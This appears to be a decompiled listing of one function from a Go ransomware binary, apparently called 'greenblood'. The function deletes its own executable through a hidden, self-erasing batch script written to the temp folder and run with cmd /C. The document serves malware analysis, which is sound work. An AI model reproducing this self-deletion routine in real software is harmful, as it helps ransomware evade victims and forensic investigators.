
/* WARNING: Unknown calling convention */
/* Name: main.removeExecutable
   Start: 004dd780
   End: 004dd9a0 */

void main_removeExecutable(void)

{
  undefined8 extraout_RAX;
  undefined8 extraout_RAX_00;
  undefined8 extraout_RAX_01;
  undefined8 extraout_RAX_02;
  int extraout_RAX_03;
  exec_Cmd *extraout_RAX_04;
  syscall_SysProcAttr *extraout_RAX_05;
  syscall_SysProcAttr *extraout_RAX_06;
  syscall_SysProcAttr *psVar1;
  int extraout_RCX;
  undefined8 extraout_RCX_00;
  undefined8 extraout_RBX;
  undefined8 extraout_RBX_00;
  undefined8 extraout_RBX_01;
  undefined8 extraout_RBX_02;
  undefined8 *extraout_R11;
  int unaff_R14;
  undefined1 local_68 [16];
  char *local_58;
  undefined8 uStack_50;
  char *local_48;
  undefined8 uStack_40;
  runtime__type *local_28 [2];
  runtime__type *local_18;
  
                    /* /root/victims/ransom/daf/enc.go:932 */
  while (&uStack_50 <= *(undefined8 **)(unaff_R14 + 0x10)) {
                    /* /root/victims/ransom/daf/enc.go:932 */
    runtime_morestack_noctxt();
  }
                    /* /root/victims/ransom/daf/enc.go:933 */
  os_Executable();
                    /* /root/victims/ransom/daf/enc.go:934 */
  if (extraout_RCX == 0) {
                    /* /root/victims/ransom/daf/enc.go:933 */
                    /* /root/victims/ransom/daf/enc.go:939 */
                    /* /root/victims/ransom/daf/enc.go:946 */
    runtime_convTstring(extraout_RAX,extraout_RBX);
    local_28[0] = &datatype_String_string;
    runtime_convTstring(extraout_RAX,extraout_RBX);
    local_18 = &datatype_String_string;
                    /* /root/victims/ransom/daf/enc.go:939 */
    fmt_Sprintf("\n@echo off\ntimeout /t 5 /nobreak >nul\n:try\ndel /f /q \"%s\"\nif exist \"%s\" goto try\ndel /f /q \"%%~f0\"\n"
                ,99,local_28,2,2);
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/os/file.go#L471} */
    os_tempDir();
                    /* /root/victims/ransom/daf/enc.go:948 */
    uStack_50 = 0x16;
    local_58 = "cleanup_greenblood.bat";
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/path/filepath/path.go#L131}
                        */
    path_filepath_join(local_68,2,2);
                    /* /root/victims/ransom/daf/enc.go:949 */
    runtime_stringtoslicebyte(0,extraout_RAX_00,extraout_RBX_00);
    os_WriteFile(extraout_RAX_01,extraout_RBX_01,extraout_RAX_02,extraout_RBX_02,extraout_RCX_00,
                 0x1a4);
    if (extraout_RAX_03 == 0) {
                    /* /root/victims/ransom/daf/enc.go:953 */
      uStack_40 = 2;
      local_48 = "/C";
      os_exec_Command("cmd",3,&local_48,2,2);
                    /* /root/victims/ransom/daf/enc.go:954 */
      runtime_newobject(&datatype_Struct_syscall_SysProcAttr);
      extraout_RAX_05->HideWindow = true;
      psVar1 = extraout_RAX_05;
      if (runtime_writeBarrier._0_4_ != 0) {
        runtime_gcWriteBarrier2();
        *extraout_R11 = extraout_RAX_06;
        extraout_R11[1] = extraout_RAX_04->SysProcAttr;
        psVar1 = extraout_RAX_06;
      }
      extraout_RAX_04->SysProcAttr = psVar1;
                    /* /root/victims/ransom/daf/enc.go:955 */
      os_exec___Cmd__Start(extraout_RAX_04);
                    /* /root/victims/ransom/daf/enc.go:956 */
      return;
    }
                    /* /root/victims/ransom/daf/enc.go:950 */
    return;
  }
                    /* /root/victims/ransom/daf/enc.go:935 */
  return;
}

